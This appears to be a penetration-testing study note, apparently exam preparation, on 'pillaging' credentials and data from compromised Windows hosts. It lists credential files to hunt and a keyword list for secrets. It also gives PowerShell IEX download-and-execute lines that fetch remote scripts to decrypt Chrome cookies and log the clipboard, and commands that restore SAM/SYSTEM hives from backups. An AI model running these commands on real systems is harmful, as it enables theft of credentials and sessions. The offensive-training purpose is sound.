---
tags:
  - cpts
  - penetration-testing
  - pillaging

date: "{{DATE}}"
status: complete
difficulty: intermediate

---

# Pillaging

> **🎯 Objective:** Systematically extract credentials, sensitive information, and intelligence from compromised systems.

---

## 📋 Overview

**Pillaging** is the systematic process of data extraction from compromised systems to gather credentials, sensitive information, and intelligence for further network access. Focus on installed applications, configuration files, browser data, clipboard content, and backup systems for maximum information yield.

**Key Concepts:**
- Installed Application Enumeration
- Configuration File Hunting
- Browser Data Extraction
- Clipboard Monitoring
- Backup System Enumeration

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
dir "C:\Program Files"
dir "C:\Program Files (x86)"
```

### Service-Specific Enumeration
```powershell
$INSTALLED = Get-ItemProperty HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\* | Select-Object DisplayName, DisplayVersion, InstallLocation
$INSTALLED += Get-ItemProperty HKLM:\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\* | Select-Object DisplayName, DisplayVersion, InstallLocation
$INSTALLED | ?{ $_.DisplayName -ne $null } | sort-object -Property DisplayName -Unique | Format-Table -AutoSize
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weakly encrypted mRemoteNG configurations | Compromised credentials | High |
| Unencrypted browser cookies | Direct access to web applications | Medium |
| Clipboard monitoring scripts | Capture of sensitive data | Low |
| Backup system enumeration | Exposure of sensitive files | Critical |

### Misconfiguration Checklist
- [ ] Weak encryption on configuration files
- [ ] Insecure backup repository permissions
- [ ] Lack of application security policies
- [ ] Unrestricted clipboard access

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: mRemoteNG Configuration File Access
```bash
# Default mRemoteNG config location:
%USERPROFILE%\APPDATA\Roaming\mRemoteNG\confCons.xml

# Check for mRemoteNG installation:
ls "C:\Program Files\mRemoteNG"
ls C:\Users\*\AppData\Roaming\mRemoteNG
```

### Attack Vector 2: Browser Cookie Extraction
```powershell
# Firefox cookies database:
copy $env:APPDATA\Mozilla\Firefox\Profiles\*.default-release\cookies.sqlite .

# Chrome cookies decryption:
IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/S3cur3Th1sSh1t/PowerSharpPack/master/PowerSharpBinaries/Invoke-SharpChromium.ps1')
Invoke-SharpChromium -Command "cookies slack.com"
```

### Attack Vector 3: Clipboard Monitoring
```powershell
# Monitor clipboard for credentials:
IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/inguardians/Invoke-Clipboard/master/Invoke-Clipboard.ps1')
Invoke-ClipboardLogger
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Extract SAM and SYSTEM hives:
restic.exe -r <repository_path> restore <snapshot_id> --target C:\Restore
cd C:\Restore\C\Windows\System32\config
```

### Persistence & Lateral Movement
```powershell
# Use extracted credentials for lateral movement:
Invoke-SessionGopher -Username "admin" -Password "Sup9rC0mpl2xPa$$ws0921lk"
```

---

## 🗺️ Exam Mental Model

```text
Pillaging -> Installed Application Enumeration -> mRemoteNG Configuration File Access -> Browser Cookie Extraction -> Clipboard Monitoring -> Backup System Enumeration
```

> [!SUCCESS] Pillaging Rule of Thumb
> Always prioritize high-value data sources and use automation tools for efficient extraction.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| mRemoteNG configuration file access | Monitor file system changes | Encrypt configurations with strong passwords |
| Browser cookie extraction | Implement browser security policies | Use secure cookies with HttpOnly and Secure flags |
| Clipboard monitoring scripts | Monitor clipboard activity | Protect sensitive data in real-time |
| Backup system enumeration | Monitor backup repository access | Restrict permissions to authorized users |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Systematic enumeration of installed applications reveals attack vectors.
> 2. mRemoteNG often stores credentials with weak/default encryption.
> 3. Browser cookies provide direct access to web applications.
> 4. Clipboard monitoring captures password manager usage.
> 5. Backup systems contain copies of sensitive system files.
> 6. Multiple data sources require a comprehensive extraction strategy.
> 7. Automation tools are essential for efficient pillaging operations.

---

## 🔗 Related Topics

- [[HTB/FootPrinting/Enumeration]]
- [[Exploitation]]
- [[CPTS-PREP-OFFSec/attacking-enterprise-networks/post-exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: Pillaging
- [ ] CTF Challenge: Extract Slack cookies using Chrome
- [ ] Reproduce exploit manually without tools